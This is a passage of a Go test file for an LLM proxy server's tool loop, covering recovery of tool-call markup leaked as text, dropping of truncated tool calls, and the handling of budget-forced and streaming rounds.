/*
 * Copyright (c) 2026. TxnLab Inc.
 * SPDX-License-Identifier: FSL-1.1-ALv2
 */

package server

import (
	"bytes"
	"encoding/json"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"filippo.io/age"

	"github.com/TxnLab/zerosignal/go/ticket"
	prototools "github.com/TxnLab/zerosignal/go/tools"
	"github.com/TxnLab/zerosignal/go/wire"
	"github.com/TxnLab/zs-node/internal/tools"
)

// leakMarkup is the exact shape from the incident report: GLM-4.x's native
// tool-call template arriving as visible content because the upstream never
// parsed it into a structured call.
const leakMarkup = `<tool_call>zs_web_search<arg_key>query</arg_key><arg_value>concrete countertops</arg_value></tool_call>`

// truncatedLeakMarkup is a span generation stopped INSIDE, in GLM's own
// multi-line template rather than the single-line form a markdown renderer
// collapses it into. Both halves matter: no closer ever arrives, so the
// ordinary scan parses no call at all, and the newline after the tool name is
// what a name check has to trim through. Every fixture here was single-line
// until this one, and the multi-line shape went undetected the whole time.
const truncatedLeakMarkup = "<tool_call>zs_web_search\n<arg_key>query</arg_key>\n<arg_value>concrete counter"

// chatBodyWithContent builds a non-streaming chat response whose assistant
// message carries content and no tool_calls — the shape the loop reads as
// "this is the final answer".
func chatBodyWithContent(content string) []byte {
	msg, _ := json.Marshal(map[string]any{"role": "assistant", "content": content})
	body, _ := json.Marshal(map[string]any{
		"choices": []any{map[string]any{"index": 0, "message": json.RawMessage(msg), "finish_reason": "stop"}},
		"usage":   map[string]any{"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15},
	})
	return body
}

// chatBodyWithFinishReason is chatBodyWithContent with the finish reason under
// the caller's control, for the length-terminated cases.
func chatBodyWithFinishReason(content, finishReason string) []byte {
	msg, _ := json.Marshal(map[string]any{"role": "assistant", "content": content})
	body, _ := json.Marshal(map[string]any{
		"choices": []any{map[string]any{"index": 0, "message": json.RawMessage(msg), "finish_reason": finishReason}},
		"usage":   map[string]any{"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15},
	})
	return body
}

// responsesBodyWithText is chatBodyWithContent's Responses twin.
func responsesBodyWithText(text string) []byte {
	body, _ := json.Marshal(map[string]any{
		"output": []any{map[string]any{
			"type": "message", "role": "assistant", "id": "msg_1",
			"content": []any{map[string]any{"type": "output_text", "text": text}},
		}},
		"usage": map[string]any{"input_tokens": 10, "output_tokens": 5, "total_tokens": 15},
	})
	return body
}

// responsesBodyIncomplete is responsesBodyWithText for a round the upstream cut
// off at the output-token cap.
func responsesBodyIncomplete(text string) []byte {
	body, _ := json.Marshal(map[string]any{
		"status":             "incomplete",
		"incomplete_details": map[string]any{"reason": "max_output_tokens"},
		"output": []any{map[string]any{
			"type": "message", "role": "assistant", "id": "msg_1",
			"content": []any{map[string]any{"type": "output_text", "text": text}},
		}},
		"usage": map[string]any{"input_tokens": 10, "output_tokens": 5, "total_tokens": 15},
	})
	return body
}

func chatBodyWithStructuredCalls(finishReason string, calls ...map[string]any) []byte {
	body, _ := json.Marshal(map[string]any{
		"choices": []any{map[string]any{
			"index":         0,
			"message":       map[string]any{"role": "assistant", "content": nil, "tool_calls": calls},
			"finish_reason": finishReason,
		}},
		"usage": map[string]any{"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15},
	})
	return body
}

func chatStructuredCall(id, name, arguments string) map[string]any {
	return map[string]any{
		"id": id, "type": "function",
		"function": map[string]any{"name": name, "arguments": arguments},
	}
}

func responsesBodyWithStructuredCalls(status string, calls ...map[string]any) []byte {
	output := make([]any, len(calls))
	for i := range calls {
		output[i] = calls[i]
	}
	body, _ := json.Marshal(map[string]any{
		"status": status,
		"output": output,
		"usage":  map[string]any{"input_tokens": 10, "output_tokens": 5, "total_tokens": 15},
	})
	return body
}

func responsesStructuredCall(id, name, arguments string) map[string]any {
	return map[string]any{
		"id": id, "type": "function_call", "call_id": id,
		"name": name, "arguments": arguments,
	}
}

// ---------- non-streaming recovery ----------

func TestToolLoop_Chat_NonStream_DropsIncompleteStructuredCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)
	prov := &scriptedProvider{chatResps: [][]byte{
		chatBodyWithStructuredCalls("length", chatStructuredCall("drop", "zs_web_search", `{"query":`)),
	}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	raw, _ := io.ReadAll(resp.Body)
	if stub.execCount != 0 {
		t.Fatalf("incomplete call executed %d times", stub.execCount)
	}
	if strings.Contains(string(raw), `"id":"drop"`) {
		t.Errorf("incomplete call remained in final response: %s", raw)
	}
	if !strings.Contains(string(raw), `"finish_reason":"length"`) {
		t.Errorf("length outcome was not preserved: %s", raw)
	}
}

func TestToolLoop_Chat_NonStream_MixedStructuredCallsReplayOnlyComplete(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)
	prov := &scriptedProvider{chatResps: [][]byte{
		chatBodyWithStructuredCalls("length",
			chatStructuredCall("keep", "zs_web_search", `{}`),
			chatStructuredCall("drop", "zs_web_search", `{"query":`)),
		chatBodyWithContent("done"),
	}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	io.ReadAll(resp.Body)
	if stub.execCount != 1 {
		t.Fatalf("complete built-in executed %d times, want 1", stub.execCount)
	}
	if len(prov.lastChatBodies) != 2 {
		t.Fatalf("upstream calls = %d, want 2", len(prov.lastChatBodies))
	}
	replay := string(prov.lastChatBodies[1])
	if strings.Contains(replay, `"drop"`) {
		t.Errorf("dropped call became replay history/orphan: %s", replay)
	}
	if !strings.Contains(replay, `"keep"`) {
		t.Errorf("complete call or its result missing from replay: %s", replay)
	}
}

func TestToolLoop_Responses_NonStream_DropsIncompleteStructuredCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)
	prov := &scriptedProvider{respondResps: [][]byte{
		responsesBodyWithStructuredCalls("incomplete", responsesStructuredCall("drop", "zs_web_search", `{"query":`)),
	}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendResponses(t, srv, `{"model":"gpt-test","input":"q","tools":[{"type":"zs_web_search"}]}`)
	raw, _ := io.ReadAll(resp.Body)
	if stub.execCount != 0 {
		t.Fatalf("incomplete call executed %d times", stub.execCount)
	}
	if strings.Contains(string(raw), `"id":"drop"`) {
		t.Errorf("incomplete call remained in final response: %s", raw)
	}
	if !strings.Contains(string(raw), `"status":"incomplete"`) {
		t.Errorf("incomplete outcome was not preserved: %s", raw)
	}
}

func TestToolLoop_Responses_NonStream_MixedStructuredCallsReplayOnlyComplete(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)
	prov := &scriptedProvider{respondResps: [][]byte{
		responsesBodyWithStructuredCalls("incomplete",
			responsesStructuredCall("keep", "zs_web_search", `{}`),
			responsesStructuredCall("drop", "zs_web_search", `{"query":`)),
		responsesBodyWithText("done"),
	}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendResponses(t, srv, `{"model":"gpt-test","input":"q","tools":[{"type":"zs_web_search"}]}`)
	io.ReadAll(resp.Body)
	if stub.execCount != 1 {
		t.Fatalf("complete built-in executed %d times, want 1", stub.execCount)
	}
	if len(prov.lastRespBodies) != 2 {
		t.Fatalf("upstream calls = %d, want 2", len(prov.lastRespBodies))
	}
	replay := string(prov.lastRespBodies[1])
	if strings.Contains(replay, `"drop"`) {
		t.Errorf("dropped call became replay history/orphan: %s", replay)
	}
	if !strings.Contains(replay, `"keep"`) {
		t.Errorf("complete call or its result missing from replay: %s", replay)
	}
}

func TestToolLoop_Chat_NonStream_RecoversLeakedToolCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[{"title":"hit"}]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	final := []byte(`{"choices":[{"index":0,"message":{"role":"assistant","content":"Concrete is fine."},"finish_reason":"stop"}],"usage":{"prompt_tokens":30,"completion_tokens":20,"total_tokens":50}}`)
	prov := &scriptedProvider{chatResps: [][]byte{chatBodyWithContent(leakMarkup), final}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if prov.chatCalls != 2 {
		t.Fatalf("chatCalls = %d, want 2 — the leaked call should have been recovered and run", prov.chatCalls)
	}
	if stub.lastArgs == nil {
		t.Fatal("tool was never invoked — the leaked call was not recovered")
	}
	if !strings.Contains(string(stub.lastArgs), "concrete countertops") {
		t.Errorf("tool args = %s, want the parsed query", stub.lastArgs)
	}
	raw, _ := io.ReadAll(resp.Body)
	if strings.Contains(string(raw), "tool_call>") {
		t.Errorf("markup reached the client:\n%s", raw)
	}

	// The repaired assistant turn must CLAIM the call. Without it the second
	// request carries a tool result with no matching tool_call, and a strict
	// upstream (z.ai) rejects the whole thing with an opaque 400 1210.
	if len(prov.lastChatBodies) < 2 {
		t.Fatalf("only %d upstream bodies captured", len(prov.lastChatBodies))
	}
	var second struct {
		Messages []struct {
			Role       string `json:"role"`
			ToolCallID string `json:"tool_call_id"`
			ToolCalls  []struct {
				ID string `json:"id"`
			} `json:"tool_calls"`
		} `json:"messages"`
	}
	if err := json.Unmarshal(prov.lastChatBodies[1], &second); err != nil {
		t.Fatalf("parse second body: %v", err)
	}
	var assistantCallID, toolMsgID string
	for _, m := range second.Messages {
		if m.Role == "assistant" && len(m.ToolCalls) > 0 {
			assistantCallID = m.ToolCalls[0].ID
		}
		if m.Role == "tool" {
			toolMsgID = m.ToolCallID
		}
	}
	if assistantCallID == "" {
		t.Fatal("replayed assistant turn carries no tool_calls — the tool message is an orphan")
	}
	if toolMsgID == "" || toolMsgID != assistantCallID {
		t.Errorf("tool_call_id %q does not match the assistant's %q", toolMsgID, assistantCallID)
	}
}

func TestToolLoop_Responses_NonStream_RecoversLeakedToolCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	final := responsesBodyWithText("Done.")
	prov := &scriptedProvider{respondResps: [][]byte{responsesBodyWithText(leakMarkup), final}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendResponses(t, srv, `{"model":"gpt-test","input":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if prov.respondCalls != 2 {
		t.Fatalf("respondCalls = %d, want 2", prov.respondCalls)
	}
	if stub.lastArgs == nil {
		t.Fatal("tool was never invoked")
	}
	// The synthesized function_call must be present for the function_call_output
	// that follows it to have a call_id to bind to.
	if len(prov.lastRespBodies) < 2 {
		t.Fatalf("only %d upstream bodies captured", len(prov.lastRespBodies))
	}
	second := string(prov.lastRespBodies[1])
	if !strings.Contains(second, `"function_call"`) {
		t.Errorf("second request carries no function_call item:\n%s", second)
	}
	if strings.Contains(second, "tool_call>") {
		t.Errorf("markup was replayed to the model:\n%s", second)
	}
}

// ---------- the three false-positive gates ----------

func TestToolLoop_Chat_NonStream_UnregisteredMarkupIsNotRecovered(t *testing.T) {
	reg := tools.NewRegistry()
	reg.Register(&stubTool{typ: "zs_web_search", content: `{}`})

	const other = `<tool_call>get_weather<arg_key>city</arg_key><arg_value>Denver</arg_value></tool_call>`
	prov := &scriptedProvider{chatResps: [][]byte{chatBodyWithContent(other)}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if prov.chatCalls != 1 {
		t.Fatalf("chatCalls = %d, want 1 — a tool we never offered must not be run", prov.chatCalls)
	}
	raw, _ := io.ReadAll(resp.Body)
	if !strings.Contains(string(raw), "get_weather") {
		t.Errorf("an unrecognized span must be left in the answer, not eaten:\n%s", raw)
	}
}

func TestToolLoop_Chat_NonStream_ProseWithMarkupIsShippedNotRecovered(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	answer := "A call looks like " + leakMarkup + " and that is the syntax."
	prov := &scriptedProvider{chatResps: [][]byte{chatBodyWithContent(answer)}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"explain"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 200 {
		t.Fatalf("status = %d", resp.StatusCode)
	}
	if prov.chatCalls != 1 {
		t.Fatalf("chatCalls = %d, want 1 — a round that answered must not be recovered", prov.chatCalls)
	}
	if stub.lastArgs != nil {
		t.Fatal("tool ran for a round that produced a real answer")
	}
	raw, _ := io.ReadAll(resp.Body)
	out := string(raw)
	if strings.Contains(out, "tool_call>") {
		t.Errorf("markup should still be stripped from the shipped answer:\n%s", out)
	}
	if !strings.Contains(out, "and that is the syntax") {
		t.Errorf("the real answer was lost:\n%s", out)
	}
}

// ---------- budget-forced round ----------

// forceBudget puts the loop on the forced-final path. Enforcement alone is not
// enough: the reserve has to be big enough for the INITIAL request to pass the
// up-front budget check (otherwise the turn is refused before any tool runs)
// while still being small enough that the aggregate crosses it once a tool
// result has been appended. reserveInputCount below sizes it.
func forceBudget(srv *Server) {
	srv.cfg.Zs.Reserve.EnforceInputBudget = true
}

// reserveInputCount is the InputCount used by sendChatBudgeted. Comfortably
// above the initial body's token bound and comfortably below the bound after
// one tool result has been folded in.
const reserveInputCount = 120

// sendChatBudgeted is sendChat with a reserve big enough to admit the request
// but small enough that the tool loop trips the input-budget guard on its
// second iteration. mustReserve's fixed InputCount:10 refuses the request
// outright under enforcement, which tests the wrong thing.
func sendChatBudgeted(t *testing.T, srv *Server, body string) *http.Response {
	t.Helper()
	return sendChatReserved(t, srv, body, reserveInputCount)
}

// sendChatReserved is sendChatBudgeted with the reserve size as a parameter.
// The calibration tests (input_budget_projection_test.go) need a reserve large
// enough that tokenize's 32-token FlatMargin isn't the dominant term, which is
// what makes a bound-vs-calibrated difference observable at all.
func sendChatReserved(t *testing.T, srv *Server, body string, inputCount uint64) *http.Response {
	t.Helper()
	return sendReserved(t, srv, "/v1/chat/completions", body, inputCount)
}

// sendResponsesReserved is the /v1/responses twin of sendChatReserved.
func sendResponsesReserved(t *testing.T, srv *Server, body string, inputCount uint64) *http.Response {
	t.Helper()
	return sendReserved(t, srv, "/v1/responses", body, inputCount)
}

func sendReserved(t *testing.T, srv *Server, path, body string, inputCount uint64) *http.Response {
	t.Helper()
	proxyID, err := age.GenerateX25519Identity()
	if err != nil {
		t.Fatal(err)
	}
	b, _ := json.Marshal(ticket.ReserveRequest{
		Model:          "gpt-test",
		InputCount:     inputCount,
		MaxOutputCount: 64,
		ProxyRecipient: proxyID.Recipient().String(),
		Deployment:     srv.deployment,
	})
	sealed, err := wire.SealReserveRequest(b, nodeSealRecipient(srv))
	if err != nil {
		t.Fatal(err)
	}
	req := httptest.NewRequest(http.MethodPost, "/v1/zs/reserve", bytes.NewReader(sealed))
	req.Header.Set("Content-Type", wire.SealedReserveContentType)
	rec := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("reserve: status=%d body=%s", rec.Code, rec.Body.String())
	}
	tk := decodeReserveWith(t, rec, proxyID).Ticket
	registerReplyIdentity(tk.TicketID, proxyID)

	txID := "TX-" + tk.TicketID[:8]
	envelope, ephemeral := wrapWithTicket(t, srv, []byte(body), txID, tk.TicketID, nodeSealRecipient(srv))
	req2 := httptest.NewRequest(http.MethodPost, path, bytes.NewReader(envelope))
	req2.Header.Set("Content-Type", wire.EncryptedContentType)
	rr := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rr, req2)
	return decryptResponse(t, rr.Result(), ephemeral, txID, tk.TicketID)
}

func TestToolLoop_Chat_NonStream_BudgetForcedLeak_ZeroCostError(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	first := []byte(`{"choices":[{"index":0,"message":{"role":"assistant","content":null,"tool_calls":[{"id":"c1","type":"function","function":{"name":"zs_web_search","arguments":"{\"query\":\"a\"}"}}]},"finish_reason":"tool_calls"}],"usage":{"prompt_tokens":10,"completion_tokens":5,"total_tokens":15}}`)
	// Every subsequent (forced) round leaks, including the one re-ask.
	leakResp := chatBodyWithContent(leakMarkup)
	prov := &scriptedProvider{chatResps: [][]byte{first, leakResp, leakResp, leakResp}}
	srv := newToolLoopServer(t, prov, reg)
	forceBudget(srv)

	resp := sendChatBudgeted(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	if resp.StatusCode != 502 {
		t.Fatalf("status = %d, want 502", resp.StatusCode)
	}
	raw, _ := io.ReadAll(resp.Body)
	out := string(raw)
	if !strings.Contains(out, "tool_call_markup_leak") {
		t.Fatalf("want the dedicated error code, got:\n%s", out)
	}
	if strings.Contains(out, "tool_call>") || strings.Contains(out, "arg_value") {
		t.Errorf("markup reached the client:\n%s", out)
	}
}

// ---------- streaming ----------

func chatStreamContentFrames(content string) [][]byte {
	return [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"role":"assistant","content":` + mustJSONString(content) + `}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}`),
		[]byte(`{"choices":[],"usage":{"prompt_tokens":20,"completion_tokens":10,"total_tokens":30}}`),
		[]byte(`[DONE]`),
	}
}

func mustJSONString(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}

func TestToolLoop_Chat_Stream_RecoversLeakedToolCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	prov := &scriptedProvider{chatStreamResps: [][][]byte{
		chatStreamContentFrames(leakMarkup),
		chatStreamContentFrames("Here is the answer."),
	}}
	srv := newToolLoopServer(t, prov, reg)

	r := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"stream":true,"tools":[{"type":"zs_web_search"}]}`)
	if r.StatusCode != 200 {
		t.Fatalf("status = %d", r.StatusCode)
	}
	raw, _ := io.ReadAll(r.Body)
	out := string(raw)
	if prov.chatStreamCalls != 2 {
		t.Fatalf("chatStreamCalls = %d, want 2 — the leaked call should have been recovered", prov.chatStreamCalls)
	}
	if stub.lastArgs == nil {
		t.Fatal("tool was never invoked")
	}
	if !strings.Contains(out, "Here is the answer.") {
		t.Errorf("the recovered round's real answer never arrived:\n%s", out)
	}
	// The leaked round's own [DONE] must not reach the wire: a client stops
	// reading there, before the recovered answer.
	if n := strings.Count(out, "[DONE]"); n != 1 || strings.Index(out, "[DONE]") < strings.Index(out, "Here is the answer.") {
		t.Errorf("want one [DONE], after the recovered answer; got %d:\n%s", n, out)
	}
}

// A truncated stream can leave a tool call ANNOUNCED but never completed: the
// upstream sent `{id, name, arguments:""}` and then hit the token cap, and a
// backend that discards the round's structured calls (Kronk >=1.30.4) never
// sends the completing delta at all.
//
// The stitcher faithfully reports that as a tool call, so `hayaiCalls` is
// non-empty and the leak classifier is never even consulted — the loop would
// dispatch a tool the model never finished asking for, with empty arguments.
func TestToolLoop_Chat_Stream_TruncatedRoundDropsAnnouncedCallWithNoArguments(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	// Announce only, then a length stop. No arguments ever arrive.
	dangling := [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":"c1","type":"function","function":{"name":"zs_web_search","arguments":""}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"length"}]}`),
		[]byte(`{"choices":[],"usage":{"prompt_tokens":20,"completion_tokens":10,"total_tokens":30}}`),
		[]byte(`[DONE]`),
	}
	prov := &scriptedProvider{chatStreamResps: [][][]byte{dangling}}
	srv := newToolLoopServer(t, prov, reg)

	r := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"stream":true,"tools":[{"type":"zs_web_search"}]}`)
	if r.StatusCode != 200 {
		t.Fatalf("status = %d", r.StatusCode)
	}
	raw, _ := io.ReadAll(r.Body)
	out := string(raw)

	if stub.lastArgs != nil {
		t.Errorf("tool ran with arguments %q — the model never finished asking for it", stub.lastArgs)
	}
	if prov.chatStreamCalls != 1 {
		t.Errorf("chatStreamCalls = %d, want 1 — the dangling call must not drive another round", prov.chatStreamCalls)
	}
	if !strings.Contains(out, `"finish_reason":"length"`) {
		t.Errorf("length terminal was lost when the incomplete call was removed:\n%s", out)
	}
	if strings.Contains(out, "upstream_truncated") {
		t.Errorf("legitimate length termination was replaced with upstream_truncated:\n%s", out)
	}
	receiptAt, doneAt := strings.Index(out, `"actual_input_count"`), strings.Index(out, "[DONE]")
	if receiptAt < 0 || doneAt < 0 || receiptAt > doneAt {
		t.Errorf("receipt must precede [DONE]:\n%s", out)
	}
}

func TestToolLoop_Responses_Stream_TruncatedRoundDropsAnnouncedCallAndPreservesIncomplete(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	dangling := [][]byte{
		[]byte(`{"type":"response.output_item.added","output_index":0,"item":{"id":"it_fc","type":"function_call","call_id":"call_1","name":"zs_web_search","arguments":""}}`),
		[]byte(`{"type":"response.incomplete","response":{"status":"incomplete","incomplete_details":{"reason":"max_output_tokens"},"usage":{"input_tokens":20,"output_tokens":10,"total_tokens":30},"output":[{"id":"it_fc","type":"function_call","call_id":"call_1","name":"zs_web_search","arguments":""}]}}`),
		[]byte(`[DONE]`),
	}
	prov := &scriptedProvider{respStreamResps: [][][]byte{dangling}}
	srv := newToolLoopServer(t, prov, reg)

	r := sendResponses(t, srv, `{"model":"gpt-test","input":"q","stream":true,"tools":[{"type":"zs_web_search"}]}`)
	if r.StatusCode != http.StatusOK {
		t.Fatalf("status = %d", r.StatusCode)
	}
	raw, _ := io.ReadAll(r.Body)
	out := string(raw)
	if stub.execCount != 0 {
		t.Fatalf("incomplete Responses call executed %d times", stub.execCount)
	}
	if prov.respStreamCalls != 1 {
		t.Fatalf("respStreamCalls = %d, want 1", prov.respStreamCalls)
	}
	if !strings.Contains(out, `"type":"response.incomplete"`) {
		t.Errorf("response.incomplete terminal was lost:\n%s", out)
	}
	if strings.Contains(out, "upstream_truncated") {
		t.Errorf("legitimate response.incomplete was replaced with upstream_truncated:\n%s", out)
	}
	// The terminal repeats the round's output snapshot. A built-in call the
	// node dropped and never ran must not ride out in it — a Responses client
	// reads a function_call in output[] as one IT has to execute.
	if strings.Contains(out, "zs_web_search") {
		t.Errorf("dropped built-in call leaked to the client in the terminal snapshot:\n%s", out)
	}
	// The outcome itself is legitimate and must survive the sanitation.
	if !strings.Contains(out, `"status":"incomplete"`) || !strings.Contains(out, `"total_tokens":30`) {
		t.Errorf("sanitizing the terminal lost the round's status or usage:\n%s", out)
	}
	receiptAt, doneAt := strings.Index(out, `"actual_input_count"`), strings.Index(out, "[DONE]")
	if receiptAt < 0 || doneAt < 0 || receiptAt > doneAt {
		t.Errorf("receipt must precede [DONE]:\n%s", out)
	}
}

// The same announce, but its arguments DID arrive before the cap. A complete
// call is still a complete call; only the unfinished ones are dropped.
// A zero-argument call is legitimate, and some backends render it as
// `arguments: ""` where OpenAI renders `{}`. On a round the upstream ended
// cleanly the model DID finish asking, so the emptiness is its final word and
// the call must still run — dropping it would hand the caller a
// `finish_reason: "tool_calls"` with no calls in it.
func TestToolLoop_Chat_Stream_CleanStopKeepsEmptyArgumentCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	round := [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":"c1","type":"function","function":{"name":"zs_web_search","arguments":""}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"tool_calls"}]}`),
		[]byte(`{"choices":[],"usage":{"prompt_tokens":20,"completion_tokens":10,"total_tokens":30}}`),
		[]byte(`[DONE]`),
	}
	prov := &scriptedProvider{chatStreamResps: [][][]byte{
		round,
		chatStreamContentFrames("Here is the answer."),
	}}
	srv := newToolLoopServer(t, prov, reg)

	r := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"stream":true,"tools":[{"type":"zs_web_search"}]}`)
	if r.StatusCode != 200 {
		t.Fatalf("status = %d", r.StatusCode)
	}
	raw, _ := io.ReadAll(r.Body)
	out := string(raw)

	if stub.lastArgs == nil {
		t.Fatal("a zero-argument call on a cleanly-stopped round must still run")
	}
	if prov.chatStreamCalls != 2 {
		t.Errorf("chatStreamCalls = %d, want 2 — the call must drive another round", prov.chatStreamCalls)
	}
	if !strings.Contains(out, "Here is the answer.") {
		t.Errorf("the answer round never reached the client:\n%s", out)
	}
}

// The non-streaming twin of the case above.
func TestToolLoop_Chat_NonStream_CleanStopKeepsEmptyArgumentCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)
	prov := &scriptedProvider{chatResps: [][]byte{
		chatBodyWithStructuredCalls("tool_calls", chatStructuredCall("zero", "zs_web_search", ``)),
		chatBodyWithContent("done"),
	}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"tools":[{"type":"zs_web_search"}]}`)
	raw, _ := io.ReadAll(resp.Body)
	if stub.execCount != 1 {
		t.Fatalf("zero-argument call executed %d times, want 1", stub.execCount)
	}
	if prov.chatCalls != 2 {
		t.Errorf("chatCalls = %d, want 2", prov.chatCalls)
	}
	if strings.Contains(string(raw), `"tool_calls":[]`) {
		t.Errorf("empty tool_calls array shipped to the client: %s", raw)
	}
}

// The Responses twin: status "completed" is the model finishing, so an
// empty-argument function_call item must still dispatch.
func TestToolLoop_Responses_NonStream_CleanStopKeepsEmptyArgumentCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)
	prov := &scriptedProvider{respondResps: [][]byte{
		responsesBodyWithStructuredCalls("completed", responsesStructuredCall("zero", "zs_web_search", ``)),
		responsesBodyWithText("done"),
	}}
	srv := newToolLoopServer(t, prov, reg)

	resp := sendResponses(t, srv, `{"model":"gpt-test","input":"q","tools":[{"type":"zs_web_search"}]}`)
	io.ReadAll(resp.Body)
	if stub.execCount != 1 {
		t.Fatalf("zero-argument call executed %d times, want 1", stub.execCount)
	}
}

func TestToolLoop_Chat_Stream_TruncatedRoundKeepsCompletedCall(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	completed := [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":"c1","type":"function","function":{"name":"zs_web_search","arguments":""}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":"{\"query\":\"algo\"}"}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"length"}]}`),
		[]byte(`{"choices":[],"usage":{"prompt_tokens":20,"completion_tokens":10,"total_tokens":30}}`),
		[]byte(`[DONE]`),
	}
	prov := &scriptedProvider{chatStreamResps: [][][]byte{
		completed,
		chatStreamContentFrames("Here is the answer."),
	}}
	srv := newToolLoopServer(t, prov, reg)

	r := sendChat(t, srv, `{"model":"gpt-test","messages":[{"role":"user","content":"q"}],"stream":true,"tools":[{"type":"zs_web_search"}]}`)
	if r.StatusCode != 200 {
		t.Fatalf("status = %d", r.StatusCode)
	}
	io.ReadAll(r.Body)

	if stub.lastArgs == nil {
		t.Fatal("a call whose arguments completed before the cap must still run")
	}
	if !strings.Contains(string(stub.lastArgs), "algo") {
		t.Errorf("tool args = %s, want the completed arguments", stub.lastArgs)
	}
}

// The headline case. A budget-forced round that comes back as markup must put
// NOTHING on the wire — and after one re-ask that also leaks, the turn ends
// with the dedicated error and a zero-cost receipt rather than markup-as-answer.
func TestToolLoop_Chat_Stream_BudgetForcedLeak_NothingOnTheWire(t *testing.T) {
	stub := &stubTool{typ: "zs_web_search", content: `{"results":[]}`}
	reg := tools.NewRegistry()
	reg.Register(stub)

	toolRound := [][]byte{
		[]byte(`{"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"c1","type":"function","function":{"name":"zs_web_search","arguments":"{\"query\":\"a\"}"}}]}}]}`),
		[]byte(`{"choices":[{"index":0,"delta":{},"finish_reason":"tool_calls"}]}`),
		[]byte(`{"choices":[],"usage":{"prompt_tokens":8,"completion_tokens":2,"total_tokens":10}}`),
		[]byte(`[DONE]`),
	}
	leakRound := chatStreamContentFrames(leakMarkup)
	prov := &scriptedProvider{chatStreamResps: [][][]byte{toolRound, leakRound, leakRound, leakRound}}
	srv := newToolLoopServer(t, prov, reg)
	forceBudget(srv)

